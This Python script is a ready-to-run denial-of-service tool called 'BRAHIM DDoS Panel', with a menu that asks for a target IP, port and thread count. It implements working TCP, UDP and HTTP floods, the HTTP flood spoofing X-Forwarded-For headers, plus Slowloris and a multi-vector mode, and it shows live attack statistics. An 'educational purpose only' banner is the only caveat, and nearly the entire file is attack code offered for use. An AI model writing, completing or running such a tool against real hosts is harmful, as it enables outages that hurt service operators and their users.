#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import threading
import socket
import random
import time
import os
import sys
from datetime import datetime

class BRAHIMDDoSPanel:
    def __init__(self):
        self.attack_running = False
        self.packets_sent = 0
        self.requests_sent = 0
        self.start_time = None
        self.target_ip = ""
        self.target_port = 0
        self.threads_count = 0
        self.attack_method = ""
        
    def clear_screen(self):
        os.system('clear' if os.name == 'posix' else 'cls')
    
    def show_banner(self):
        banner = """
╔══════════════════════════════════════════════════════════════════════════════╗
║                                                                              ║
║    ██████╗ ██████╗  █████╗ ██╗  ██╗██╗███╗   ███╗                           ║
║    ██╔══██╗██╔══██╗██╔══██╗██║  ██║██║████╗ ████║                           ║
║    ██████╔╝██████╔╝███████║███████║██║██╔████╔██║                           ║
║    ██╔══██╗██╔══██╗██╔══██║██╔══██║██║██║╚██╔╝██║                           ║
║    ██████╔╝██║  ██║██║  ██║██║  ██║██║██║ ╚═╝ ██║                           ║
║    ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚═╝     ╚═╝                           ║
║                                                                              ║
║                      ██████╗ ██████╗ ██████╗ ███████╗                       ║
║                      ██╔══██╗██╔══██╗██╔══██╗██╔════╝                       ║
║                      ██║  ██║██║  ██║██║  ██║███████╗                       ║
║                      ██║  ██║██║  ██║██║  ██║╚════██║                       ║
║                      ██████╔╝██████╔╝██████╔╝███████║                       ║
║                      ╚═════╝ ╚═════╝ ╚═════╝ ╚══════╝                       ║
║                                                                              ║
║                    🚀 B R A H I M  DDOS PANEL 🚀                           ║
║                         CREATED BY BRAHIM                                   ║
║                     EDUCATIONAL PURPOSE ONLY                                ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
        """
        print(banner)
    
    def generate_random_packet(self, size=1490):
        return random._urandom(size)
    
    def tcp_syn_flood(self):
        while self.attack_running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                sock.connect((self.target_ip, self.target_port))
                for _ in range(50):
                    packet = self.generate_random_packet(random.randint(500, 1500))
                    sock.send(packet)
                    self.packets_sent += 1
                sock.close()
            except:
                pass
    
    def udp_flood(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while self.attack_running:
            try:
                packet = self.generate_random_packet()
                sock.sendto(packet, (self.target_ip, self.target_port))
                self.packets_sent += 1
            except:
                pass
    
    def http_flood(self):
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36'
        ]
        
        while self.attack_running:
            try:
                import requests
                headers = {
                    'User-Agent': random.choice(user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                }
                response = requests.get(f"http://{self.target_ip}:{self.target_port}/", 
                                      headers=headers, timeout=2, verify=False)
                self.requests_sent += 1
            except:
                pass
    
    def slowloris_attack(self):
        while self.attack_running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(10)
                sock.connect((self.target_ip, self.target_port))
                sock.send(f"GET / HTTP/1.1\r\nHost: {self.target_ip}\r\n".encode())
                sock.send("User-Agent: Mozilla/5.0\r\n".encode())
                sock.send("Content-Length: 1000000\r\n".encode())
                
                keep_count = 0
                while self.attack_running and keep_count < 100:
                    sock.send(f"X-{keep_count}: {random.randint(1000,9999)}\r\n".encode())
                    keep_count += 1
                    time.sleep(15)
                sock.close()
            except:
                pass
    
    def multi_vector_attack(self):
        methods = [self.tcp_syn_flood, self.udp_flood, self.http_flood]
        while self.attack_running:
            method = random.choice(methods)
            method()
    
    def show_attack_stats(self):
        while self.attack_running:
            elapsed = time.time() - self.start_time
            total_attacks = self.packets_sent + self.requests_sent
            rate = total_attacks / elapsed if elapsed > 0 else 0
            
            self.clear_screen()
            self.show_banner()
            print(f"🎯 Target: {self.target_ip}:{self.target_port}")
            print(f"⚡ Method: {self.attack_method}")
            print(f"📊 Threads: {self.threads_count}")
            print(f"⏰ Duration: {int(elapsed)}s")
            print(f"📦 Packets Sent: {self.packets_sent}")
            print(f"🌐 Requests Sent: {self.requests_sent}")
            print(f"🚀 Total Attacks: {total_attacks}")
            print(f"💨 Attack Rate: {rate:.2f}/second")
            print(f"🟢 Status: ATTACKING...")
            print(f"👑 Created by: B R A H I M")
            print("\nPress Ctrl+C to stop the attack")
            time.sleep(2)
    
    def start_attack(self, target_ip, target_port, threads_count, attack_method):
        self.target_ip = target_ip
        self.target_port = target_port
        self.threads_count = threads_count
        self.attack_method = attack_method
        self.attack_running = True
        self.start_time = time.time()
        
        # اختيار طريقة الهجوم
        if attack_method == "TCP":
            attack_func = self.tcp_syn_flood
        elif attack_method == "UDP":
            attack_func = self.udp_flood
        elif attack_method == "HTTP":
            attack_func = self.http_flood
        elif attack_method == "SLOWLORIS":
            attack_func = self.slowloris_attack
        else:
            attack_func = self.multi_vector_attack
        
        # إطلاق الخيوط
        threads = []
        for i in range(threads_count):
            thread = threading.Thread(target=attack_func)
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # إطلاق عرض الإحصائيات
        stats_thread = threading.Thread(target=self.show_attack_stats)
        stats_thread.daemon = True
        stats_thread.start()
        
        try:
            while self.attack_running:
                time.sleep(1)
        except KeyboardInterrupt:
            self.stop_attack()
    
    def stop_attack(self):
        self.attack_running = False
        print("\n\n🛑 Stopping attack...")
        time.sleep(2)
        
        total_attacks = self.packets_sent + self.requests_sent
        duration = time.time() - self.start_time
        
        print(f"📊 Final Statistics:")
        print(f"   • Total Duration: {int(duration)} seconds")
        print(f"   • Total Packets: {self.packets_sent}")
        print(f"   • Total Requests: {self.requests_sent}")
        print(f"   • Grand Total: {total_attacks}")
        print(f"   • Average Rate: {total_attacks/duration:.2f} attacks/second")
        print(f"   • Creator: B R A H I M")
        print("\n✅ Attack completed!")
    
    def show_menu(self):
        self.clear_screen()
        self.show_banner()
        
        print("🔧 CONFIGURATION SETUP")
        print("="*50)
        
        # إدخال الـ IP
        while True:
            ip = input("🎯 Enter Target IP: ").strip()
            if ip:
                self.target_ip = ip
                break
            else:
                print("❌ Please enter a valid IP address!")
        
        # إدخال البورت
        while True:
            try:
                port = int(input("🔌 Enter Target Port: ").strip())
                if 1 <= port <= 65535:
                    self.target_port = port
                    break
                else:
                    print("❌ Port must be between 1 and 65535!")
            except ValueError:
                print("❌ Please enter a valid port number!")
        
        # إدخال عدد الخيوط
        while True:
            try:
                threads = int(input("🧵 Enter Number of Threads (100-10000): ").strip())
                if 100 <= threads <= 10000:
                    self.threads_count = threads
                    break
                else:
                    print("❌ Threads must be between 100 and 10000!")
            except ValueError:
                print("❌ Please enter a valid number!")
        
        # اختيار طريقة الهجوم
        print("\n⚡ SELECT ATTACK METHOD:")
        print("1. TCP SYN Flood (Fast)")
        print("2. UDP Flood (Powerful)")
        print("3. HTTP Flood (Web)")
        print("4. Slowloris (Stealth)")
        print("5. MULTI-VECTOR (All Methods)")
        
        while True:
            choice = input("🎪 Choose method (1-5): ").strip()
            if choice == "1":
                self.attack_method = "TCP"
                break
            elif choice == "2":
                self.attack_method = "UDP"
                break
            elif choice == "3":
                self.attack_method = "HTTP"
                break
            elif choice == "4":
                self.attack_method = "SLOWLORIS"
                break
            elif choice == "5":
                self.attack_method = "MULTI-VECTOR"
                break
            else:
                print("❌ Please choose 1-5!")
        
        # تأكيد الإعدادات
        self.clear_screen()
        self.show_banner()
        print("✅ CONFIGURATION CONFIRMED:")
        print(f"   🎯 Target: {self.target_ip}:{self.target_port}")
        print(f"   ⚡ Method: {self.attack_method}")
        print(f"   📊 Threads: {self.threads_count}")
        print(f"   🚀 Power: ULTIMATE")
        print(f"   👑 Creator: B R A H I M")
        
        input("\nPress Enter to LAUNCH ATTACK 🚀 or Ctrl+C to cancel...")
        
        # بدء الهجوم
        try:
            self.start_attack(self.target_ip, self.target_port, self.threads_count, self.attack_method)
        except Exception as e:
            print(f"💥 Error: {e}")
        finally:
            input("\nPress Enter to return to menu...")
            self.show_menu()

def main():
    try:
        panel = BRAHIMDDoSPanel()
        panel.show_menu()
    except KeyboardInterrupt:
        print("\n\n👋 Goodbye! - B R A H I M")
        sys.exit(0)

if __name__ == "__main__":
    main()